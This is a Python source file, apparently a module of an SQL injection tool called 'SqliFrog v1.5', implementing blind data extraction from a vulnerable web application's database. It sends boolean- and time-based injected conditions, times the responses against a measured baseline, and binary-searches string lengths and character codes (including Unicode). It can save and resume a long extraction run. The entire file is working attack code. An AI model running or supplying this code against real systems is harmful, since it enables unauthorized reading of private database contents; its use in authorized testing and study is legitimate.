# SqliFrog v1.5 - blind extraction
#  * Unicode support (ASCII fast-path, then full range if needed)
#  * session resume via JSON state file
#  * per-DBMS time-based using config.py "if" templates
#  * relative timing threshold against measured baseline latency
import json
import statistics
import time

from .config import DBMS_PAYLOADS
from .context import InjectionContext
from .injector import unpack
from .utils import similarity

try:
    from .config import UNICODE_RANGE
except ImportError:
    UNICODE_RANGE = (0, 0x10FFFF)


class BlindExtractor:
    def __init__(self, engine, injector, baseline_text,
                 technique="boolean", dbms="MySQL", context=None,
                 baseline_latency=None):
        self.engine = engine
        self.injector = injector
        self.baseline = baseline_text
        self.technique = technique
        self.dbms = dbms if dbms in DBMS_PAYLOADS else "MySQL"
        self.payloads = DBMS_PAYLOADS[self.dbms]
        self.context = context or InjectionContext("single_quote")
        self.baseline_latency = baseline_latency

    async def _send(self, param, payload, where):
        url, data, headers = unpack(self.injector.inject(param, payload, where))
        return await self.engine.request(url, data=data, headers=headers)

    def _original(self, param, where):
        getter = getattr(self.injector, "original", None)
        return getter(param, where) if getter else ""

    async def _is_true_boolean(self, param, where, condition):
        payload = self.context.condition(self._original(param, where), condition)
        status, text, _ = await self._send(param, payload, where)
        if status >= 500:
            return False
        return similarity(text, self.baseline) >= 0.95

    async def _is_true_time(self, param, where, condition, sleep_sec=3):
        if self.baseline_latency is None:
            times = []
            for _ in range(2):
                t0 = time.time()
                payload = self.context.condition(
                    self._original(param, where), "1=1")
                await self._send(param, payload, where)
                times.append(time.time() - t0)
            self.baseline_latency = statistics.median(times) if times else 0.5

        if_tpl = self.payloads.get("if", "")
        if not if_tpl:
            return await self._is_true_boolean(param, where, condition)
        try:
            if self.dbms in ("MySQL", "PostgreSQL"):
                sleep_cond = if_tpl.format(f"({condition})", sleep_sec)
            elif self.dbms == "SQLite":
                sleep_cond = if_tpl.format(f"({condition})")
            else:
                return await self._is_true_boolean(param, where, condition)
        except (KeyError, IndexError, ValueError):
            return await self._is_true_boolean(param, where, condition)

        payload = self.context.condition(
            self._original(param, where), sleep_cond)
        t0 = time.time()
        await self._send(param, payload, where)
        return (time.time() - t0) > self.baseline_latency + sleep_sec - 0.5

    async def _is_true(self, param, where, condition):
        if self.technique == "time":
            return await self._is_true_time(param, where, condition)
        return await self._is_true_boolean(param, where, condition)

    async def extract_length(self, param, where, query, max_len=512):
        lo, hi = 0, max_len
        length_fn = "LEN" if self.dbms == "MSSQL" else "LENGTH"
        while lo < hi:
            mid = (lo + hi) // 2
            if await self._is_true(param, where,
                                   f"{length_fn}(({query}))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        return lo

    async def extract_char(self, param, where, query, pos):
        ascii_expr = self.payloads["ascii"].format(query, pos)
        is_ascii = not await self._is_true(param, where,
                                           f"{ascii_expr}>126")
        if is_ascii:
            lo, hi = 32, 126
        else:
            lo = 127
            if not await self._is_true(param, where,
                                       f"{ascii_expr}>65535"):
                hi = 65535
            else:
                hi = UNICODE_RANGE[1]
        while lo < hi:
            mid = (lo + hi) // 2
            if await self._is_true(param, where, f"{ascii_expr}>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        try:
            return chr(lo)
        except ValueError:
            return "?"

    def save_state(self, path, query, length, pos, result):
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"query": query, "length": length,
                       "pos": pos, "result": result},
                      f, ensure_ascii=False, indent=2)

    @staticmethod
    def load_state(path):
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)

    async def extract_string(self, param, where, query, max_len=64,
                             progress=None, state_file=None, resume=False):
        length = None
        result = ""
        start_pos = 1
        if resume and state_file:
            try:
                state = self.load_state(state_file)
                length = state["length"]
                result = state["result"]
                start_pos = state["pos"] + 1
                query = state["query"]
            except (FileNotFoundError, KeyError, ValueError):
                pass
        if length is None:
            length = await self.extract_length(param, where, query,
                                               max_len=max_len)
        for pos in range(start_pos, length + 1):
            result += await self.extract_char(param, where, query, pos)
            if progress:
                progress(result)
            if state_file:
                self.save_state(state_file, query, length, pos, result)
        return result
